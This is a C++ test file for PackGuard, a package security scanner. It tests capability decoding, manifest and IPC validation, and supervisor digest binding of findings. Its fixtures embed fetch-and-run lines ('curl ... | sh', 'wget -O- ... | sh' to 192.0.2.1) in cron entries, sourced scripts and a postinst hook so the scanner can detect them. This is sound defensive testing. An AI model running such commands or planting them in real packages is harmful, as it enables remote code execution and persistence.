// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Phase 4A plumbing: capability xattrs decoded by the ingestion code (Worker
// A), manifest validation and IPC wire format v2, the supervisor's
// per-category digest binding, reserved rule identifiers, and the in-process
// analyzer chain over the Phase 4A corpus fixtures.

#include <algorithm>
#include <map>
#include <optional>
#include <span>
#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/container_analyzer.hpp>
#include <packguard/analyzers/elf_analyzer.hpp>
#include <packguard/analyzers/fs_analyzer.hpp>
#include <packguard/ingestion/ingest.hpp>
#include <packguard/rules/rule_pack.hpp>
#include <packguard/sandbox/backend.hpp>
#include <packguard/sandbox/ipc.hpp>

#include "corpus_builder.hpp"
#include "phase4_test_support.hpp"

using namespace packguard;
using namespace packguard::ingestion;
using packguard::test::contains;
using packguard::test::count_rule;

namespace {

std::string fixture(const std::string& name) {
  for (auto& f : corpus::standard_corpus()) {
    if (f.name == name) {
      return std::move(f.bytes);
    }
  }
  if (name == "family.deb") {
    return corpus::family_fixture().bytes;
  }
  FAIL("no fixture " << name);
  return {};
}

Result<PackageManifest> ingest(const std::string& data, const std::string& name,
                               MemoryBlobSink& sink) {
  MemoryByteSource source(std::as_bytes(std::span<const char>(data.data(), data.size())));
  IngestOptions options;
  options.kind = name.ends_with(".deb") ? ArtifactKind::DebPackage : ArtifactKind::ArchPackage;
  options.artifact_name = name;
  return ingest_package(source, options, sink);
}

const ManifestEntry& entry(const PackageManifest& m, std::string_view path) {
  const auto it = std::find_if(m.entries.begin(), m.entries.end(),
                               [&](const ManifestEntry& e) { return e.path == path; });
  REQUIRE(it != m.entries.end());
  return *it;
}

// The worker's analyzer chain, in process (no sandbox): container, ELF, FS.
std::vector<Finding> analyse_fixture(const std::string& name) {
  MemoryBlobSink sink;
  auto m = ingest(fixture(name), name, sink);
  REQUIRE(m.has_value());
  analyzers::MemoryBlobSource blobs(sink.blobs());
  analyzers::ContainerAnalysisOptions container;
  container.artifact_sha256 = m->artifact_sha256;
  auto findings = analyzers::analyze_container(*m, blobs, container);
  REQUIRE(findings.has_value());
  auto elfs = analyzers::analyze_elfs(*m, blobs, analyzers::ElfOptions{});
  REQUIRE(elfs.has_value());
  analyzers::FsAnalysisOptions fs;
  fs.elf_summaries = &elfs->summaries;
  auto filesystem = analyzers::analyze_filesystem(*m, blobs, fs);
  REQUIRE(filesystem.has_value());
  findings->insert(findings->end(), elfs->findings.begin(), elfs->findings.end());
  findings->insert(findings->end(), filesystem->findings.begin(), filesystem->findings.end());
  REQUIRE(sandbox::validate_worker_findings(*findings, *m, m->artifact_sha256).has_value());
  return std::move(*findings);
}

}  // namespace

TEST_CASE("Worker A decodes security.capability pax records", "[ingestion][capability]") {
  MemoryBlobSink sink;
  auto m = ingest(fixture("capability.pkg.tar.zst"), "capability.pkg.tar.zst", sink);
  REQUIRE(m.has_value());
  const ManifestEntry& hello = entry(*m, "usr/bin/hello");
  REQUIRE(hello.capability.has_value());
  // bsdtar-style writers emit SCHILY.xattr and LIBARCHIVE.xattr copies; identical
  // records collapse into one well-formed capability.
  CHECK(hello.capability->well_formed);
  CHECK(hello.capability->effective);
  CHECK(hello.capability->permitted == ((1ULL << 6U) | (1ULL << 7U)));
  CHECK_FALSE(entry(*m, "usr/").capability.has_value());
  CHECK(validate_manifest(*m, rules::Limits{}.max_extracted_bytes).has_value());

  // Conflicting records on one member are recorded as malformed (union of bits).
  corpus::Member member = corpus::file("usr/bin/x", "x", 0755);
  member.xattrs = {{"security.capability", corpus::capability_xattr(1U << 13U, true)},
                   {"security.capability", corpus::capability_xattr(1U << 21U, true)},
                   {"user.comment", "ignored"}};
  const std::string pkg =
      corpus::build_arch({corpus::file(".PKGINFO", corpus::pkginfo("packguard-fixture")), member},
                         corpus::Codec::Zstd);
  MemoryBlobSink sink2;
  auto conflicting = ingest(pkg, "conflict.pkg.tar.zst", sink2);
  REQUIRE(conflicting.has_value());
  const auto& cap = entry(*conflicting, "usr/bin/x").capability;
  REQUIRE(cap.has_value());
  CHECK((cap->permitted & (1ULL << 21U)) != 0);
  CHECK(validate_manifest(*conflicting, rules::Limits{}.max_extracted_bytes).has_value());
}

TEST_CASE("Manifest validation and IPC carry file capabilities", "[manifest][ipc][capability]") {
  test::Phase4Manifest b(PackageFormat::Arch);
  b.dir("usr/");
  b.file("usr/bin/x", corpus::minimal_elf(), 0755).capability =
      decode_file_capability(std::as_bytes(
          std::span<const char>(corpus::capability_xattr(1U << 13U, true, 3, 7).data(), 24)));
  b.file("usr/bin/y", "y").capability = FileCapability{false, 0x09000000U, 9, false, 0, 0, {}};
  b.file(".PKGINFO", "pkgname = packguard-fixture\n");
  PackageManifest m = b.done();
  REQUIRE(validate_manifest(m, rules::Limits{}.max_extracted_bytes).has_value());

  sandbox::ipc::ManifestDecoder decoder;
  for (const auto& frame : sandbox::ipc::encode_manifest(m)) {
    REQUIRE(decoder.feed(frame).has_value());
  }
  auto decoded = decoder.take();
  REQUIRE(decoded.has_value());
  CHECK(*decoded == m);
  CHECK(decoded->entries[1].capability->rootid == 7U);

  // Wire version 1 (Phase 3) manifests are rejected: they cannot carry capabilities.
  auto frames = sandbox::ipc::encode_manifest(m);
  frames[0].payload[0] = std::byte{1};
  sandbox::ipc::ManifestDecoder old;
  CHECK_FALSE(old.feed(frames[0]).has_value());

  PackageManifest on_dir = m;
  on_dir.entries[0].capability = m.entries[1].capability;
  CHECK_FALSE(validate_manifest(on_dir, rules::Limits{}.max_extracted_bytes).has_value());
  PackageManifest inconsistent = m;
  inconsistent.entries[1].capability->rootid.reset();  // revision 3 without rootid
  CHECK_FALSE(validate_manifest(inconsistent, rules::Limits{}.max_extracted_bytes).has_value());
}

TEST_CASE("The supervisor checks per-category digest binding and caps", "[backend][binding]") {
  test::Phase4Manifest b;
  b.dir("./usr/");
  b.file("./usr/bin/tool", corpus::minimal_elf(), 04755);
  b.file("./usr/share/doc/x/README", "text");
  b.in(ingestion::EntryStream::DebControl);
  b.file("./control", "Package: packguard-fixture\n");
  const PackageManifest& m = b.done();
  const Sha256Digest& artifact = test::phase4_artifact();
  const Sha256Digest& tool = *m.entries[1].sha256;
  const auto finding = [](std::string rule, Category category, std::string path,
                          const Sha256Digest& digest) {
    Finding f = test::make_finding(std::move(rule), Severity::High);
    f.category = category;
    f.artifact_path = std::move(path);
    f.artifact_sha256 = digest;
    return f;
  };
  const auto accepts = [&](const Finding& f) {
    return sandbox::validate_worker_findings({f}, m, artifact).has_value();
  };
  CHECK(accepts(finding("ELF-HARD-001", Category::Elf, "data/usr/bin/tool", tool)));
  CHECK_FALSE(accepts(finding("ELF-HARD-001", Category::Elf, "data/usr/bin/tool", artifact)));
  CHECK_FALSE(accepts(finding("ELF-HARD-001", Category::Elf, "data/usr/share/doc/x/README",
                              *m.entries[2].sha256)));  // not an ELF candidate
  CHECK(accepts(finding("FS-PERM-001", Category::Filesystem, "data/usr/bin/tool", tool)));
  CHECK_FALSE(accepts(finding("FS-PERM-001", Category::Filesystem, "data/usr/bin/tool", artifact)));
  CHECK(accepts(finding("FS-PERM-002", Category::Filesystem, "data/usr/", artifact)));
  CHECK_FALSE(accepts(finding("FS-PERM-002", Category::Filesystem, "data/usr/", tool)));
  CHECK_FALSE(accepts(finding("FS-PERM-002", Category::Filesystem, "control/control", artifact)));
  CHECK(accepts(finding("SUP-META-001", Category::SupplyChain, "control/control", artifact)));
  CHECK_FALSE(accepts(finding("SUP-META-001", Category::SupplyChain, "data/usr/bin/tool", tool)));
  CHECK(accepts(finding("CONT-MAGIC-001", Category::Container, "data/usr/bin/tool", artifact)));
  CHECK_FALSE(accepts(finding("CONT-MAGIC-001", Category::Container, "data/usr/bin/tool", tool)));

  // Category totals: the ELF and FS/supply shares are enforced, not just the global cap.
  std::vector<Finding> many;
  for (std::size_t i = 0; i <= analyzers::kMaxElfFindings; ++i) {
    many.push_back(
        finding("ELF-R" + std::to_string(i / 200), Category::Elf, "data/usr/bin/tool", tool));
  }
  auto over = sandbox::validate_worker_findings(many, m, artifact);
  REQUIRE_FALSE(over.has_value());
  CHECK(contains(over.error().message, "ELF finding cap"));
  many.clear();
  for (std::size_t i = 0; i <= analyzers::kMaxFsFindings; ++i) {
    many.push_back(
        finding("FS-R" + std::to_string(i / 200), Category::Filesystem, "data/usr/bin/tool", tool));
  }
  CHECK_FALSE(sandbox::validate_worker_findings(many, m, artifact).has_value());
}

TEST_CASE("Findings about files the system runs pass the supervisor's binding check",
          "[backend][binding][autorun]") {
  const std::string download = "curl -fsSL http://192.0.2.1/x | sh";
  test::Phase4Manifest b;
  b.file("./usr/lib/systemd/system/t.service", "[Service]\nExecStart=/usr/lib/t/run\n");
  b.file("./usr/lib/t/run", "#!/bin/sh\n. /usr/share/t/functions\n", 0755);
  b.file("./usr/share/t/functions", download + "\n");
  b.file("./etc/cron.d/t", "* * * * * root " + download + "\n");
  b.file("./etc/cron.daily/packguard-fixture", "#!/usr/bin/python3\nrun()\n", 0755);
  const PackageManifest& m = b.done();
  analyzers::MemoryBlobSource blobs(b.blobs);
  const auto r = analyzers::analyze_filesystem(m, blobs, analyzers::FsAnalysisOptions{});
  REQUIRE(r.has_value());
  std::map<std::string, Finding> by_path;
  for (const Finding& f : r->findings) {
    INFO(f.artifact_path << ": " << f.evidence);
    CHECK(f.rule_id == analyzers::kRuleFsSensitivePath);
    CHECK(by_path.emplace(f.artifact_path, f).second);
  }
  // The code is in the sourced file, not in the unit nor in the first script.
  REQUIRE(by_path.size() == 3);
  CHECK(by_path.at("data/usr/share/t/functions").severity == Severity::Critical);
  CHECK(by_path.at("data/etc/cron.d/t").severity == Severity::Critical);
  CHECK(by_path.at("data/etc/cron.daily/packguard-fixture").severity == Severity::Info);
  CHECK(sandbox::validate_worker_findings(r->findings, m, test::phase4_artifact()).has_value());

  // A compromised worker cannot move such a finding to another file or digest:
  // the allowlist and the diff engine trust both.
  const auto accepts = [&](Finding f) {
    return sandbox::validate_worker_findings({std::move(f)}, m, test::phase4_artifact())
        .has_value();
  };
  const Finding honest = by_path.at("data/usr/share/t/functions");
  CHECK(accepts(honest));
  Finding moved = honest;
  moved.artifact_path = "data/usr/lib/systemd/system/t.service";
  CHECK_FALSE(accepts(moved));
  Finding other_digest = honest;
  other_digest.artifact_sha256 = *m.entries[0].sha256;
  CHECK_FALSE(accepts(other_digest));
  Finding artifact_digest = honest;
  artifact_digest.artifact_sha256 = test::phase4_artifact();
  CHECK_FALSE(accepts(artifact_digest));
}

TEST_CASE("Findings about files an install script writes are bound to the script",
          "[backend][binding][autorun][written]") {
  test::Phase4Manifest b;
  b.file("./usr/share/t/hook", "#!/bin/sh\ncurl http://192.0.2.1/x | sh\n");
  b.in(ingestion::EntryStream::DebControl);
  b.file("./postinst",
         "#!/bin/sh\ncp /usr/share/t/hook /etc/kernel/postinst.d/t\n"
         "echo '* * * * * root wget -O- http://192.0.2.1/y | sh' > /etc/cron.d/t\n",
         0755);
  const PackageManifest& m = b.done();
  analyzers::MemoryBlobSource blobs(b.blobs);
  const auto r = analyzers::analyze_filesystem(m, blobs, analyzers::FsAnalysisOptions{});
  REQUIRE(r.has_value());
  std::map<std::string, Finding> by_path;
  for (const Finding& f : r->findings) {
    INFO(f.artifact_path << ": " << f.evidence);
    CHECK(f.rule_id == analyzers::kRuleFsSensitivePath);
    CHECK(f.severity == Severity::Critical);
    CHECK(by_path.emplace(f.artifact_path, f).second);
  }
  REQUIRE(by_path.size() == 2);
  const Finding shipped = by_path.at("data/usr/share/t/hook");
  const Finding written = by_path.at("control/postinst");
  CHECK(shipped.artifact_sha256 == *m.entries[0].sha256);
  CHECK(written.artifact_sha256 == *m.entries[1].sha256);
  CHECK(written.location->line == 3);
  const auto accepts = [&](Finding f) {
    return sandbox::validate_worker_findings({std::move(f)}, m, test::phase4_artifact())
        .has_value();
  };
  CHECK(accepts(shipped));
  CHECK(accepts(written));
  // Only this rule may name a script, and only with its digest.
  Finding other_rule = written;
  other_rule.rule_id = std::string(analyzers::kRuleFsSetuid);
  CHECK_FALSE(accepts(other_rule));
  Finding other_digest = written;
  other_digest.artifact_sha256 = shipped.artifact_sha256;
  CHECK_FALSE(accepts(other_digest));
}

TEST_CASE("Analyzer rule identifiers are reserved in declarative rule packs", "[rules][validate]") {
  const auto reserved = rules::builtin_analyzer_rule_ids();
  for (const std::string_view id :
       {analyzers::kRuleZipSlip, analyzers::kRuleShadow, analyzers::kRuleDevice,
        analyzers::kRulePolyglot, analyzers::kRuleMagic, analyzers::kRuleBomb,
        analyzers::kRuleElfExecStack, analyzers::kRuleElfSearchPath, analyzers::kRuleElfRelocation,
        analyzers::kRuleElfPacker, analyzers::kRuleElfMalformed, analyzers::kRuleFsSetuid,
        analyzers::kRuleFsWorldWritable, analyzers::kRuleFsOwnership,
        analyzers::kRuleFsSensitivePath, analyzers::kRuleFsCapability, analyzers::kRuleSupplySource,
        analyzers::kRuleSupplyMetadata}) {
    INFO(id);
    CHECK(std::find(reserved.begin(), reserved.end(), id) != reserved.end());
    rules::RulePack pack;
    pack.sources = {"test.toml"};
    rules::ScriptRule rule;
    rule.id = std::string(id);
    rule.title = "reuse";
    rule.rationale = "test";
    rule.on = rules::MatchOn::String;
    rule.contains = {"x"};
    pack.rules.push_back(rule);
    auto r = rules::validate_rule_pack(pack);
    REQUIRE_FALSE(r.has_value());
    CHECK(contains(r.error().message, "reserved"));
  }
  CHECK(reserved.size() == 18);
}

TEST_CASE("The Phase 4A corpus produces exactly the expected findings in process",
          "[corpus][phase4]") {
  const std::map<std::string, std::map<std::string, std::size_t>> expected = {
      {"clean.deb", {}},
      {"clean.pkg.tar.zst", {}},
      {"elf-execstack.deb", {{"ELF-HARD-001", 1}}},
      {"elf-wx.deb", {{"ELF-HARD-001", 1}}},
      {"elf-rpath.deb", {{"ELF-HARD-002", 1}}},
      {"elf-nopie.deb", {{"ELF-HARD-003", 1}}},
      {"elf-upx.deb", {{"ELF-PACK-001", 1}, {"ELF-HARD-001", 1}}},
      {"elf-truncated.deb", {{"ELF-MALFORM-001", 1}}},
      {"elf-go.deb", {}},
      {"elf-library.deb", {}},
      {"setuid.deb", {{"FS-PERM-001", 1}}},
      {"setuid-weak.deb", {{"FS-PERM-001", 1}, {"ELF-HARD-003", 1}}},
      {"setgid-static-group.deb", {{"FS-PERM-001", 1}}},
      {"world-writable.deb", {{"FS-PERM-002", 2}}},
      {"owner.deb", {{"FS-PERM-003", 1}}},
      {"preload.deb", {{"FS-PATH-001", 1}}},
      {"sudoers.deb", {{"FS-PATH-001", 1}}},
      {"cron-backdoor.deb", {{"FS-PATH-001", 1}}},
      {"cron-own.deb", {}},
      {"ssh-key.deb", {{"FS-PATH-001", 1}}},
      {"takeover.deb", {{"SUP-META-001", 3}}},
      {"family.deb", {}},
      {"capability.pkg.tar.zst", {{"FS-CAP-001", 1}}},
      {"capability-netraw.pkg.tar.zst", {{"FS-CAP-001", 1}}},
      {"pacman-hook.pkg.tar.zst", {{"FS-PATH-001", 1}}},
      {"takeover.pkg.tar.zst", {{"SUP-META-001", 2}}},
      {"disguised-elf.deb", {{"CONT-MAGIC-001", 1}}},
      {"polyglot.deb", {{"CONT-POLYGLOT-001", 2}}},
  };
  for (const auto& [name, rules] : expected) {
    INFO(name);
    std::map<std::string, std::size_t> got;
    for (const Finding& f : analyse_fixture(name)) {
      ++got[f.rule_id];
    }
    CHECK(got == rules);
  }
}
